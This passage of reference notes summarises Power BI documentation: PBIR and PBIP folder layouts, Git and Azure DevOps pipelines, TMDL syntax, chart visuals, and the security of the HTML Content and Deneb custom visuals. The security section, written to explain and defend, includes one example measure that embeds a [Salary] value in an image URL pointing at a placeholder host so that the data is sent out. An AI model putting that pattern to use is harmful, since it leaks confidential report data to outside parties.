| Use custom regions (TopoJSON or GeoJSON, floor plans)? | [shape-map.md](visuals/shape-map.md) |
| Do spatial analysis, demographics or drive-time? | [arcgis-maps.md](visuals/arcgis-maps.md) |
| Which slicer should I use? How do sync, Select all and paste work? | [slicers-overview.md](visuals/slicers-overview.md) |
| Classic slicer styles (dropdown, list, tile, between, date picker)? | [slicer-visual.md](visuals/slicer-visual.md) |
| Slicer made of styled buttons? | [button-slicer.md](visuals/button-slicer.md) |
| Slicer with images, a hierarchy, or dropdown pills? | [list-slicer.md](visuals/list-slicer.md) |
| Filter by typed text or numbers, or collect input for a task flow? | [input-slicer.md](visuals/input-slicer.md) |
| Filter by a number or date range? | [numeric-range-slicer.md](visuals/numeric-range-slicer.md) |
| Show the last N days, months or years? | [relative-date-slicer.md](visuals/relative-date-slicer.md) |
| Add a logo or image, or make an image clickable? | [image.md](visuals/image.md) |
| Add text with live measure values, or shapes? | [text-box-and-shapes.md](visuals/text-box-and-shapes.md) |
| Add buttons for navigation, bookmarks, drill-through or Apply all slicers? | [buttons.md](visuals/buttons.md) |
| Build a page or bookmark menu automatically? | [page-and-bookmark-navigators.md](visuals/page-and-bookmark-navigators.md) |
| Embed a paginated report, or export more than 150k rows? | [paginated-report-visual.md](visuals/paginated-report-visual.md) |
| Q&A visual: how it works and when it is retired | [q-and-a.md](visuals/q-and-a.md) |
| R or Python visuals: setup, limits, retirement | [r-visual.md](visuals/r-visual.md), [python-visual.md](visuals/python-visual.md) |
| Embed a Power App (write-back)? | [power-apps-visual.md](visuals/power-apps-visual.md) |
| Run a Power Automate flow from a report? | [power-automate-visual.md](visuals/power-automate-visual.md) |

## Custom visuals (HTML Content, Deneb), in [custom-visuals/](custom-visuals/)

| Question | File |
|---|---|
| Can HTML Content or Deneb leak data out of Power BI? Which editions are safe? | [custom-visual-security.md](custom-visuals/custom-visual-security.md) |
| What does Microsoft certification guarantee about network access? | [custom-visual-security.md](custom-visuals/custom-visual-security.md) |
| What are the visualType IDs of the HTML Content and Deneb editions? | [custom-visual-security.md](custom-visuals/custom-visual-security.md) |
| Which tenant settings control custom visuals (certified only, downloads, SSO, organizational store)? | [custom-visual-security.md](custom-visuals/custom-visual-security.md) |
| What does the HTML Content Secure sanitizer strip? | [custom-visual-security.md](custom-visuals/custom-visual-security.md) |

---

## Gaps and conflicts found on Learn

- **PBIR has no page of its own.** It is documented in the PBIP report-folder page (projects-report).
- **Bar charts have no page of their own.** They are covered by the column chart page.
- **The multi-row card page returns 404.** The legacy card and multi-row card are only mentioned in the card page.
- **The Map (Bing) visual has no full reference page.** Learn only has a tips page.
- **The Q&A retirement date conflicts.** The Q&A page says February 2027. The overview says December 2026.
- **R and Python visuals retire in May 2027.** This is stated on their own pages but not on the overview.
- **The Power Automate visual isn't listed on the visualizations overview.**
- **The shape map is labeled preview on the map overview,** but its own page doesn't say so.
- **TMDL code sample naming differs.** The how-to uses `DeserializeModelFromFolder`. The overview mentions `DeserializeDatabaseFromFolder`.
- **Neither Learn nor the PBIR schema lists `visualType` values.** The schema types `visualType` as a plain string. The names in the notes come from Microsoft's report theme schema and the PBIR changelog (see [visualtype-reference.md](visuals/visualtype-reference.md)). ArcGIS, Power Apps and Power Automate aren't listed in either.
- **Not covered here:** connected goals, the separate "relative time" slicer page, the Q&A limitations page, and custom or AppSource visuals.
~~~~~

### A.2 `references/learn/custom-visuals/custom-visual-security.md`

~~~~~markdown
# Custom visual security: data-leak risks and controls (HTML Content, Deneb)

Sources, checked 2026-12-19 and 2026-12-20:
- Microsoft Learn: [certified Power BI visuals](https://learn.microsoft.com/en-us/power-bi/developer/visuals/power-bi-custom-visuals-certified)
- Microsoft Learn: [organizational visuals and tenant settings](https://learn.microsoft.com/en-us/fabric/admin/organizational-visuals)
- [Deneb enterprise and security FAQ](https://deneb.guide/enterprise)
- HTML Content repo: [`config/editions.mjs`](https://github.com/dm-p/powerbi-visuals-html-content) and `docs/sanitization-rules.md`

The Deneb FAQ and the HTML Content repo are not Microsoft Learn pages.

**Answers:**
- Can HTML Content or Deneb leak data out of Power BI?
- What does Microsoft certification guarantee about network access?
- Which edition (visualType ID) of each visual is safe to use?
- Which tenant settings control custom visuals?

## Editions and IDs

| Visual | Edition | visualType | Network access |
|---|---|---|---|
| HTML Content | **Secure** (certified, formerly "lite") | `htmlContent443BE3AD55E043BF878BED274D3A6865` | None; every payload sanitized |
| HTML Content | Standard (uncertified) | `htmlContent443BE3AD55E043BF878BED274D3A6855` | WebAccess privilege; no sanitizer |
| HTML Content | Standalone (side-load only) | `STANDALONEhtmlContent443BE3AD55E043BF878BED274D3A6855` | WebAccess privilege; no sanitizer |
| Deneb | AppSource (certified) | `deneb7E15AEF80B9E4D4F8E12924291ECE89A` | None; remote URLs in specs don't load |
| Deneb | Standalone `.pbiviz` | (own ID) | Specs may load remote images and data, subject to Deneb's URL allow-list |

## Key points
- **What certification requires:**
  - No HTTP/S or WebSocket requests may leave Power BI.
  - `fetch`, `XMLHttpRequest` and `eval` are not allowed.
  - The WebAccess privilege must be empty or omitted.
  - Microsoft reviews the source on a `certification` branch, and the compiled package must match it exactly.
  - `pbiviz package --certification-audit` flags forbidden calls.
  - Microsoft can remove certification at its discretion.
- **HTML Content Secure sanitizer:**
  - It strips `<script>`, `<iframe>`, `<object>`, `<embed>`, `<form>`, `<link>` and `<meta>`.
  - Any element with an `on…` event handler is dropped entirely.
  - External URLs in `src`, `href` and CSS `url()` are removed, as are `@import` and `@font-face`.
  - Only image `data:` URIs are allowed; raster images must be base64-encoded.
- **Deneb (AppSource):** it never makes requests itself. A spec that references a remote image or data URL simply doesn't load it.
- **How a leak would happen with an uncertified edition:** a measure such as `<img src="https://host/?v=" & [Salary]>`, or a Vega spec with a remote `url`, sends data to that host when the visual renders. The risk comes from whoever writes the measure or spec.
- **Data a visual receives but doesn't show:** a visual gets every row its fields return. HTML can hold values in markup that never displays, and they still appear in *Show as table* and *Export data*. This is the same exposure built-in visuals have.
- **Row-level security still applies:** DAX runs as the viewer, so an HTML measure only sees what that user may see.
- **Auto-updates:** AppSource visuals update themselves. A visual uploaded as a `.pbiviz` to the organizational store stays on its version until an admin selects **Update**.

## Controls
Fabric admin portal > Tenant settings > **Power BI visuals**:

| Setting | Default | Recommendation |
|---|---|---|
| Allow visuals created using the Power BI SDK | Off | On only for the groups that need custom visuals |
| Add and use certified visuals only | Off | **On.** It blocks uncertified editions. It doesn't apply to the organizational store. |
| Allow downloads from custom visuals | Off | **Off.** Visuals can't export data to files. This is separate from the export settings. |
| Allow access to the browser's local storage | On | Leave on unless policy says otherwise |
| Allow custom visuals to get user Microsoft Entra access tokens | Off | **Off** |

- **Organizational visuals:** add approved visuals here so everyone uses the same vetted version, and enable them for the Visualizations pane.
- **Power BI Desktop:** tenant settings apply to the Power BI service only. Use Group Policy to enforce the same rules in Desktop.

## Gotchas / limitations
- "Certified visuals only" doesn't cover the organizational store, so an uncertified visual added there still renders.
- PBIR files and bookmarks can contain data values (filter values), even when visuals and measures don't.
- Copied project data (CSVs, `cache.abf`) is a bigger leak risk than the visuals. Keep project folders private and keep `cache.abf` out of Git.
- The HTML Content Secure sanitizer also overrides inline `color`, `font-*` and `background` unless the visual's *Custom stylesheet* setting has a value.
~~~~~

### A.3 `references/learn/pbir/pbir-enhanced-report-format.md`

~~~~~markdown
# PBIR (Power BI enhanced report format)
Source: https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-report (last updated 2026-11-23). Learn has no separate PBIR article; PBIR is documented in the report-folder page.

**Answers:**
- How is the `definition\` folder organized (pages, visuals, bookmarks)?
- Which PBIR files are required?
- How do I convert a PBIR-Legacy report to PBIR, or keep it as Legacy?
- How are PBIR objects named, and what are the size limits?
- How do I edit PBIR files by hand safely?

## Key points
- PBIR stores the report in a `definition\` folder: one file per page, visual and bookmark, which makes diffs and merges easier.
- PBIR is publicly documented, so non-Power BI tools may edit it.
- Structure: `bookmarks\` (`[bookmarkName].bookmark.json`, `bookmarks.json`), `pages\` (`[pageName]\page.json`, `[pageName]\visuals\[visualName]\visual.json` and optional `mobile.json`, plus `pages.json`), `version.json`, `reportExtensions.json`, `report.json`.
- Required: `pages\` with at least one page folder and its `page.json`, `version.json`, `report.json`, and a `visual.json` per visual. Bookmarks, `pages.json`, `reportExtensions.json` and `mobile.json` are optional.
- `reportExtensions.json` holds report-level measures.
- Every JSON file declares a `$schema` URL; schemas live in the microsoft/json-schemas repo and give IntelliSense/validation in VS Code.
- Object names default to 20-character identifiers. You may rename the `name` property and the folder/file (letters, digits, `_`, `-`), but this can break references; restart Desktop afterwards.
- "Copy object name" on the right-click menu must first be turned on in report settings.
- `annotations` (name/value pairs) can be added to visual, page and report files; Desktop ignores them, scripts can read them.
- External edits: save in Desktop → edit → **Apply external changes**. Schema-invalid files are blocking errors; some issues (e.g. invalid `activePageName`) are auto-corrected.
- PBIR is generally available and the default format.
- Conversion: editing and saving a PBIR-Legacy report converts it automatically. Desktop keeps a backup for 30 days; the service keeps one for 28 days with **Restore as PBIR-Legacy**.
- To stay on PBIR-Legacy, don't edit the report in the service and use a Desktop release from before September 2026.

## Small example
```
definition\
├── pages\
│   ├── ReportSection1\
│   │   ├── visuals\SalesCard\visual.json
│   │   └── page.json
│   └── pages.json
├── version.json
└── report.json
```

## Gotchas / limitations
- A visual's automatic filters are written to `visual.json` only after its filter pane has been expanded once.
- Copied page folders can fail on `pageBinding.name` uniqueness (a GUID by default since June 2024).
- Copying a bookmark to another report drops visuals that don't exist there.
- Service limits: 1,000 pages per report; 1,000 visuals per page; 1,000 resource package files; 300 MB of resource package files; 300 MB total report files.
- Page/visual folders that break the naming rules are ignored by Desktop (treated as private files).
- PBIR files and bookmarks can contain data values (e.g. filter values) from the model.
~~~~~

### A.4 `references/learn/projects/pbip-azure-devops.md`

~~~~~markdown
# Azure DevOps integration with PBIP
Source: https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-azdo (last updated 2026-11-23)

**Answers:**
- How do I create an Azure DevOps Git repo for a PBIP?
- How do I clone the repo into VS Code and push a PBIP?
- Can several developers work on one PBIP?
- How does a Fabric workspace connect to Azure DevOps?

## Key points
- Steps: pick or create an Azure DevOps organization → create a project → Repos > Files > **Initialize** (empty branch) → **Clone > Clone in VS Code** → choose a local folder → save the PBIP there → commit and sync in VS Code.
- Several developers can work on one PBIP by syncing with the same repo.
- A Fabric workspace can connect to the same Azure DevOps repo; items then deploy automatically.
- Fabric Git integration is two-way: workspace ↔ repo, including changes made in the service.

## Gotchas / limitations
- None listed. Workspace connection steps are in the Fabric Git integration docs (https://learn.microsoft.com/en-us/fabric/cicd/git-integration/intro-to-git-integration).
~~~~~

### A.5 `references/learn/projects/pbip-build-pipelines.md`

~~~~~markdown
# Azure DevOps build pipelines for PBIP
Source: https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-build-pipelines (last updated 2026-11-23)

**Answers:**
- How do I set up an Azure Pipelines quality check for PBIP models and reports?
- Which tools run the checks, and where do custom rules live?
- How do branch policies and pull requests fit in?
- What happens when a rule fails?

## Key points
- Step 1: connect the Fabric workspace to an Azure DevOps branch; the branch gets one folder per workspace item.
- Step 2: Pipelines > Create Pipeline > Azure Repos Git → pick the repo → Starter pipeline → paste the YAML from the Power BI developer mode pipeline linked on the page → Save and Run.
- Two parallel jobs:
  - **Build_Datasets**: downloads Tabular Editor and runs Best Practice Analyzer rules on each semantic model folder. Custom rules: `Rules-Dataset.json` at repo root.
  - **Build_Reports**: downloads PBI Inspector and runs its rules on each report folder. Custom rules: `Rules-Report.json` at repo root.
- Default rules come from Microsoft's BestPracticeRules repo and PBI Inspector's Base-rules.json.
- Results show as warnings and errors, with a log per job. A high-severity failure fails the build.
- Step 3: branch policy on `main`: block direct commits, require pull requests, add the pipeline as a build policy.
- Step 4: in the workspace, check out a new branch, commit, and open a PR into `main`; the PR triggers the pipeline and a high-severity error blocks completion.

## Gotchas / limitations
- Tabular Editor and PBI Inspector are community tools; Microsoft does not support them.
- The page does not explain how to write rules.
- With the branch policy on, a direct commit to `main` from the workspace fails.
~~~~~

### A.6 `references/learn/projects/pbip-external-editing.md`

~~~~~markdown
# Edit PBIP files outside Power BI Desktop
Source: https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-external-editing (last updated 2026-12-18)

**Answers:**
- What do I need installed to edit PBIP files externally?
- How do I open a project in VS Code from Power BI Desktop?
- How do I apply external file changes to the open session?
- What happens to unsaved Desktop changes?

## Key points
- Prerequisites: Power BI Desktop (August 2026 release or later) on Windows, VS Code or another editor, and a project saved as PBIP.
- Keep the PBIP root path short so every file path stays under the Windows 260-character limit.
- Open VS Code from the project-name flyout in the title bar, or **Open in VS Code** on the Home ribbon. It opens the folder holding the `.pbip` or `.pbir` you opened.
- Optional: **Open with GitHub Copilot** from the same flyout, using the Power BI Authoring plugin (installed on prompt). Needs Git, VS Code, GitHub Copilot access and org policy permission.
- Workflow: save in Desktop → edit a supported file → save it → select **Apply external changes** in the banner → review, then save the project.
- Reload works on the whole report, model, or both, not on individual files or visuals.
- Power BI Desktop Bridge can apply external changes programmatically.

## Gotchas / limitations
- **Apply external changes** discards unsaved Desktop changes. **Cancel** keeps them; the external edits stay on disk but are not applied.
- Desktop and external tools can overwrite each other; save or apply before switching tools.
- Reloading resets filters and some UI state.
- Several PBIP projects in one folder are not supported with GitHub Copilot.
- PBIP only, not `.pbix`.
- If `unappliedChanges.json` exists, apply it before editing model expressions externally, or those edits are discarded.
~~~~~

### A.7 `references/learn/projects/pbip-git-integration.md`

~~~~~markdown
# Git integration with PBIP
Source: https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-git (last updated 2026-11-23)

**Answers:**
- How do I put a PBIP folder under Git using VS Code?
- What do I gain from Git for PBIP work?
- What happens in Git when I save in Power BI Desktop?

## Key points
- Benefits: backup and versioning, reverting to earlier states, branches, and familiar tools such as Azure DevOps.
- Prerequisites: Git installed, basic Git knowledge, VS Code (built-in Git support).
- Steps: open the PBIP folder in VS Code → Source Control → **Initialize Repository** → make an initial commit.
- After that, each save in Desktop changes files in the tracked folder and Git shows the diffs (the page's example: editing a measure's DAX).
- The free GitGraph extension for VS Code shows change history.

## Gotchas / limitations
- The page lists none. For `.gitignore` defaults and CRLF/autocrlf advice see [pbip-overview.md](pbip-overview.md); for a remote repo see [pbip-azure-devops.md](pbip-azure-devops.md).
~~~~~

### A.8 `references/learn/projects/pbip-overview.md`

~~~~~markdown
# Power BI Desktop projects (PBIP)
Source: https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-overview (last updated 2026-11-23)

**Answers:**
- What files and folders make up a PBIP project?
- How do I open a PBIP report or model?
- Which files can I safely edit outside Power BI Desktop?
- How can a PBIP be deployed to a Fabric workspace?

## Key points
- Saving as a PBIP (File > Save as, Power BI Project type) stores report and semantic model items as folders of plain text files.
- Root layout: `<project name>.SemanticModel/`, `<project name>.Report/`, `.gitignore`, `<project name>.pbip`.
- The `.pbip` file is a pointer to the report folder. Opening it opens the report and its model.
- Opening a `definition.pbir` inside the report folder also opens the report for editing, without needing a `.pbip`.
- Several reports and models can share one folder.
- `.gitignore` is created only if none exists. Default entries: `**/.pbi/localSettings.json` and `**/.pbi/cache.abf`.
- Model editing options: connect external tools to Power BI Desktop's Analysis Services instance, or edit TMDL in the `/definition` folder (VS Code or other tools).
- Power BI Desktop detects saved external changes and prompts you to apply them.
- Required project files that are deleted are recreated automatically on save.
- Deployment options: Fabric Git integration, Fabric REST APIs, or Power BI Desktop's Publish.
- Publish deploys a temporary PBIX and also deploys the local data cache. The other options deploy metadata only.
- JSON schemas for project files are in the microsoft/json-schemas repo, usable for validation in VS Code.
- PBIX to PBIP (and back) conversion is only possible through File > Save as, not programmatically.
- Folder details: see [pbip-semantic-model-folder.md](pbip-semantic-model-folder.md) and [pbip-report-folder.md](pbip-report-folder.md).

## Gotchas / limitations
- Hand edits can cause errors or stop Power BI Desktop from opening; fix the files before reopening.
- Schema is undocumented, so external changes are unsupported for `report.json`, `mobileState.json`, `semanticModelDiagramLayout.json`, and `diagramLayout.json`.
- Sensitivity labels are not supported.
- Diagram view is ignored when editing models in the Service.
- Windows default path limit is 260 characters. Use a short root folder.
- PBIP cannot be saved directly to OneDrive or SharePoint. Saving to a synced local folder can cause sync failures.
- Files edited outside Power BI Desktop should be UTF-8 without BOM.
- Report Linguistic Schema (page synonyms) is not supported.
- Power BI Desktop uses CRLF line endings. Configure Git autocrlf to avoid noisy diffs.
- Not supported in the Power BI Desktop version optimized for Power BI Report Server.
- RLS role members cannot be read or set through the Fabric REST API.
- Incremental refresh partitions cannot be read or set through the Fabric REST API. A single partition can be exported using the refresh policy query.
- PBIP models cannot be deployed to Azure Analysis Services or SQL Server Analysis Services.
- Automatic date tables should not be changed with external tools.
~~~~~

### A.9 `references/learn/projects/pbip-report-folder.md`

~~~~~markdown
# PBIP report folder
Source: https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-report (last updated 2026-11-23)

**Answers:**
- What files and subfolders can a PBIP report folder contain?
- Which report files are required, and which are format-specific?
- Which files should not be edited externally or committed to source control?
- What does `definition.pbir` control (byPath vs byConnection)?

## Key points
- Not every project includes every file listed here.
- `.pbi\localSettings.json`: report settings for the current user and computer only. Git ignores it by default.
- `CustomVisuals\`: metadata for private custom visuals (pbiviz). AppSource and organizational-store visuals load automatically and are not stored here.
- `StaticResources\RegisteredResources\`: report-specific resources such as custom themes, images and pbiviz files. Each file needs a matching entry in `report.json`; edits load after a Desktop restart and only for resources Desktop already loaded.
- `semanticModelDiagramLayout.json`: semantic model diagram layout. Not for external editing.
- `definition.pbir` (required): overall report definition and the semantic model reference in `datasetReference`.
- `mobileState.json`: mobile layout settings. Not for external editing.
- `report.json`: the report in PBIR-Legacy format. Not for external editing.
- `definition\` folder: the report in PBIR format; present only when saved as PBIR, and replaces `report.json`. Details: [../pbir/pbir-enhanced-report-format.md](../pbir/pbir-enhanced-report-format.md).
- `.platform`: Fabric Git integration system file.
- `definition.pbir` `version` 1.0 = PBIR-Legacy only; 4.0 or higher allows PBIR-Legacy or PBIR.
- `byPath`: relative folder path with forward slashes (absolute paths unsupported). Desktop opens that model in full edit mode.
- `byConnection`: points to a model in a Fabric workspace; the model does not open in edit mode. Fabric REST API deployments must use `byConnection`.

## Small example
```
MyReport.Report\
├── .pbi\localSettings.json      (git-ignored)
├── StaticResources\RegisteredResources\
├── definition\                  (PBIR only)
├── definition.pbir              (required)
├── mobileState.json
└── semanticModelDiagramLayout.json
```

## Gotchas / limitations
- Keep `localSettings.json` out of source control.
- A resource file with no matching `report.json` entry is not registered.
- Fabric Git integration reads only `definition.pbir`; other `*.pbir` files can exist but are ignored by it.
~~~~~

### A.10 `references/learn/projects/pbip-semantic-model-folder.md`

~~~~~markdown
# PBIP semantic model folder
Source: https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-dataset (last updated 2026-11-23)

**Answers:**
- What is inside the `.SemanticModel` folder?
- What is the difference between `model.bim` (TMSL) and the `definition\` folder (TMDL)?
- Which semantic model files should be git-ignored?
- How do I edit TMDL in VS Code and apply the changes?

## Key points
- Possible contents: `.pbi\`, `DAXQueries\`, `TMDLScripts\`, `definition\`, `model.bim`, `diagramLayout.json`, `.platform`, `definition.pbism`. Not every project includes all of them.
- `definition.pbism` is required. Its `version` sets the format: 1.0 requires TMSL in `model.bim`; 4.0 or later allows TMSL or TMDL.
- `model.bim` exists only when saved in TMSL format.
- `definition\` exists only when saved in TMDL format and replaces `model.bim` (see [../tmdl/tmdl-overview.md](../tmdl/tmdl-overview.md)).
- `.pbi\localSettings.json`: per-user, per-computer settings. Git ignores it by default.
- `.pbi\editorSettings.json`: editor settings shared across users and environments.
- `.pbi\cache.abf`: local cached copy of model and data. Git ignores it by default.
- Opening without `cache.abf` loads the model without data. If it exists, data loads and the project metadata overwrites the model definition.
- `.pbi\unappliedChanges.json`: Power Query edits saved with "Apply later". Git tracks it by default; it can be excluded.
- `DAXQueries\`: one `[Tab name].dax` file per DAX query view tab. `.pbi\daxQueries.json` holds tab settings.
- `TMDLScripts\`: one `[Tab name].tmdl` file per TMDL view tab. `.pbi\tmdlscripts.json` holds tab settings.
- `.platform`: Fabric Git integration file that keeps items linked to Git.
- `diagramLayout.json`: cannot be edited externally.
- TMDL gives one file per table, perspective, role, and culture, which makes diffs readable.
- To edit TMDL externally: save in Desktop, edit in VS Code, save, then select "Apply external changes" in the banner. The TMDL extension for VS Code is recommended.
- An invalid TMDL edit produces an error on apply or open that points at the location to fix.

## Gotchas / limitations
- Applying external changes overwrites unsaved Desktop changes (with a warning).
- If `unappliedChanges.json` exists, its queries replace external query edits when applied, so external expression edits are lost.
- Do not change automatic date tables with external tools.
- A datetime column added outside Desktop does not get a local date table, even with Auto date/time on.
- Customized synced objects in composite or Direct Lake models need the `changedProperties` property and the `PBI_RemovedChildren` annotation, or the customizations may not survive schema sync.
~~~~~

### A.11 `references/learn/tmdl/tmdl-how-to.md`

~~~~~markdown
# Get started with TMDL (code)
Source: https://learn.microsoft.com/en-us/analysis-services/tmdl/tmdl-how-to (last updated 2026-06-11)

**Answers:**
- How do I serialize a semantic model to a TMDL folder in code?
- How do I deploy an edited TMDL folder back to a model?
- Which exceptions does TMDL raise?
- How do I serialize one object or the whole model to a string or stream?

## Key points
- Easiest route: the AMO NuGet package (Analysis Services Management Objects).
- Serialize: `TmdlSerializer.SerializeDatabaseToFolder(database.Model, destinationFolder)` against a Premium/Fabric XMLA endpoint; edit the output in a text editor.
- Recommended editor: VS Code with the TMDL extension (publisher: Analysis Services).
- Deploy: `TmdlSerializer.DeserializeModelFromFolder(tmdlFolderPath)`, connect to the server, `model.CopyTo(remoteDatabase.Model)`, then `SaveChanges()`.
- `TmdlFormatException`: invalid syntax (keywords, indentation). `TmdlSerializationException`: valid text that breaks TOM metadata rules (e.g. wrong value type). Both give document path, line number and line text.
- One object to text: `TmdlSerializer.SerializeObject(object, qualifyObject)` (output starts with `ref table`).
- Whole model to text: `model.ToTmdl()`.
- Stream deserialization: `MetadataSerializationContext` with `MetadataSerializationStyle.Tmdl`, read the `*.tmdl` files, then `ToModel()`.

## Gotchas / limitations
- The how-to uses `DeserializeModelFromFolder` while the overview mentions `DeserializeDatabaseFromFolder`; check which your AMO version exposes.
- `CopyTo` + `SaveChanges` writes straight to the remote model.
~~~~~

### A.12 `references/learn/tmdl/tmdl-overview.md`

~~~~~markdown
# TMDL (Tabular Model Definition Language) overview
Source: https://learn.microsoft.com/en-us/analysis-services/tmdl/tmdl-overview (last updated 2026-06-11)

**Answers:**
- What is TMDL and which compatibility levels does it support?
- How is a TMDL folder laid out?
- How are objects, properties and expressions written?
- How do descriptions, quoting and `ref` work?

## Key points
- Object-definition syntax for tabular models at compatibility level 1200+; covers all TOM properties.
- Text-based, YAML-like; indentation expresses parent/child.
- Folder layout: one level of subfolders (`cultures\`, `perspectives\`, `roles\`, `tables\`) with one `.tmdl` file per object; root files include `database.tmdl`, `model.tmdl`, `relationships.tmdl`, `expressions.tmdl`, `dataSources.tmdl`, `functions.tmdl`.
- A table's columns, measures, hierarchies and partitions live in that table's `.tmdl` file.
- Declaration = object type + name: `table Sales`, `column 'Customer Key'`.
- Quote names in single quotes if they contain `.`, `=`, `:`, `'` or whitespace; escape `'` by doubling it.
- Properties use `:`; `=` sets a default property or expression (`measure 'Sales Amount' = SUM(...)`).
- Boolean shortcut: the property name alone (e.g. `isHidden`) means true.
- Multi-line expressions start on the next line, indented one level deeper than the object's properties.
- Triple backticks enclose an expression to keep it verbatim (including trailing whitespace).
- Descriptions: `///` lines directly above the object.
- `ref` keeps collection order on round-trip (`ref table Sales`).
- Partial declarations: one object can be spread across files (e.g. all measures in one `measures.tmdl`).
- Default indent is one tab; serializer writes camelCase; reader is case-insensitive.
- Code access: `TmdlSerializer` in Microsoft.AnalysisServices.Tabular (folder, string and stream methods). See [tmdl-how-to.md](tmdl-how-to.md).

## Small example
```tmdl
/// Sales fact table
table Sales
	measure 'Sales Amount' = SUMX('Sales', [Quantity] * [Net Price])
		formatString: $ #,##0
	column Quantity
		dataType: int64
		isHidden
		sourceColumn: Quantity
```

## Gotchas / limitations
- A property can't be declared twice, even across different files.
- Wrong indentation = parse error.
- Trailing blank lines/whitespace in expressions are trimmed unless backticks are used.
- Single-item collections don't emit `ref`.
- Expressions are read verbatim, so quotes and brackets inside DAX/M need no escaping.
- Non-expression properties must fit on one line after the colon.
~~~~~

### A.13 `references/learn/tmdl/tmdl-view-power-bi-desktop.md`

~~~~~markdown
# TMDL view in Power BI Desktop
Source: https://learn.microsoft.com/en-us/power-bi/transform-model/desktop-tmdl-view (last updated 2026-09-29)

**Answers:**
- How do I open TMDL view and script model objects into it?
- How do I preview and apply TMDL script changes?
- Where are TMDL view scripts saved in a PBIP?
- What are the limits, and how does the web version differ?

## Key points
- GA in Power BI Desktop; TMDL view on the web (service) is in preview.
- Open from the TMDL view icon on the left rail.
- Script objects by dragging them from the Data pane into the editor, or right-click > **Script TMDL** (new tab or clipboard). Scripts are `createOrReplace` commands.
- Ctrl-click to multi-select; dragging a section (measures, tables, columns) scripts everything in it.
- Editor: semantic highlighting, folding, autocomplete (Ctrl+Space), tooltips, code actions (e.g. generate lineage tags), format (Shift+Alt+F); errors in the editor and Problems pane.
- **Apply** runs the script against the model; **Preview** shows a read-only before/after diff (refresh with Update Preview).
- Multiple tabs allowed. In a PBIP each tab saves as a `.tmdl` file in `TMDLScripts\`; in a PBIX tabs save inside the file.
- Regex Find and Replace (Ctrl+F) supports bulk renames, e.g. pattern `(^\s+column\s+)(.+)` → `$1\L$2`.
- Can set properties the UI doesn't expose, e.g. `isAvailableInMdx`, `DetailRowsDefinition`, perspectives, translations.
- Web version: View and Edit modes, needs write permission, scripts are not kept, supports version-history restore.

## Small example
```tmdl
createOrReplace
	perspective SalesView
		perspectiveTable Sales
			perspectiveMeasure 'Sales Amount'
			perspectiveColumn Quantity
```

## Gotchas / limitations
- Apply changes metadata only, no data refresh: Power Query or calculated-column changes need a manual refresh.
- Renaming a field can break visuals that use it.
- To rename an object you must script its parent (column → table; table → whole model).
- `sourceColumn` is separate from the column name; Power Query relies on `sourceColumn`.
- A change needing a higher compatibility level triggers an upgrade prompt.
- Some Command palette commands aren't supported.
- Initial Git sync from a workspace doesn't include TMDL view scripts saved in a published model.
- Web: scripts are discarded when the model or browser session closes.
~~~~~

### A.14 `references/learn/visuals/anomaly-detection.md`

~~~~~markdown
# Anomaly detection (line chart analytics)
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-anomaly-detection (last updated 2026-11-27)

**visualType (PBIR):** none. Anomaly detection is the `anomalyDetection` formatting object on a `lineChart`

**Answers:** How do I flag unusual points in a time series? How do I see why a point is an anomaly? How do I tune sensitivity?

**Use it for:** flagging spikes/dips on a time-series line chart with a natural-language explanation. A line-chart feature, added from the Analytics pane.
**Field wells:** Axis (time series); Explain by (optional fields for explanations).
**Variants:** None.

## Key points
- Select the line chart → Analytics pane → Anomalies.
- Draws an expected range; points outside it are anomalies. Format shape, size, color, range style.
- Sensitivity: higher flags more points.
- Click an anomaly for ranked explanations; Add to report saves an explanation chart.

## Limitations
- Line charts with a time-series axis only; no legend, multiple values or secondary values; at least 4 points.
- Doesn't combine with forecast, min/max/average/median/percentile lines.
- Not with DirectQuery over SAP, Report Server, or live connection to Analysis Services.
- No explanations with Show value as; no drill-down to next level.
~~~~~

### A.15 `references/learn/visuals/arcgis-maps.md`

~~~~~markdown
# ArcGIS for Power BI
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualizations-arcgis (last updated 2026-12-18)

**visualType (PBIR):** not listed in Microsoft's PBIR or theme schemas

**Answers:** How do I add ArcGIS layers, basemaps and analysis? What needs an ArcGIS account? How do admins turn it off?

**Use it for:** spatial analysis, demographics, reference layers, smart symbology (Esri).
**Field wells:** Location; Latitude; Longitude; Size; Color; Tooltips.
**Variants:** Symbol types (counts/amounts, clustering); points or boundaries; basemaps.

## Key points
- Users accept Esri's terms on first use.
- Standard (no sign-in): 4 basemaps, 3,500 locations per map, 10 US demographic layers. Signed-in accounts get more.
- Tools: Layers, Basemap, Selection, Search, Analysis (measure, buffer/drive time, info cards, join layer, find similar).
- Reference layers: demographics and public HTTPS ArcGIS layers.
- Admin control: Desktop Security options, tenant setting, Group Policy `EnableArcGISMaps`.
- Report Server needs ArcGIS Enterprise sign-in (uses credits).

## Limitations
- Mobile: view only, no premium content.
- Not available in Power BI embedding without a licensed ArcGIS account.
- Select 250 points at a time; clustered points can't be used for buffer/drive time; one search area per map.
~~~~~

### A.16 `references/learn/visuals/area-chart.md`

~~~~~markdown
# Area chart (basic / layered)
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-basic-area-chart (last updated 2026-11-27)

**visualType (PBIR):** `areaChart`; stacked `stackedAreaChart`; 100% stacked `hundredPercentStackedAreaChart`

**Answers:** When should an area chart replace a line chart? Why doesn't highlighting an area filter other visuals? When do overlapping areas get hard to read?

**Use it for:** volume trends over time for one or a few series.  **Avoid when:** more than about three overlapping measures (use a line chart for trend, treemap for volume).
**Field wells:** X-axis (time field); Y-axis (measures). Same buckets as the line chart.
**Variants:** Basic (layered) area here; stacked and 100% stacked are in [line-chart.md](line-chart.md).

## Key points
- A line chart with the area underneath filled; switch with the Area chart icon.
- Sort via the … menu (Sort by, ascending/descending).
- Layered areas are semi-transparent so overlaps show; best with 2–3 series.
- Other visuals can cross-filter it.

## Limitations
- Selecting an area highlights it but does not cross-filter other visuals on the page.
- Overlapping areas make values hard to compare.
~~~~~

### A.17 `references/learn/visuals/azure-maps.md`

~~~~~markdown
# Azure Maps visual
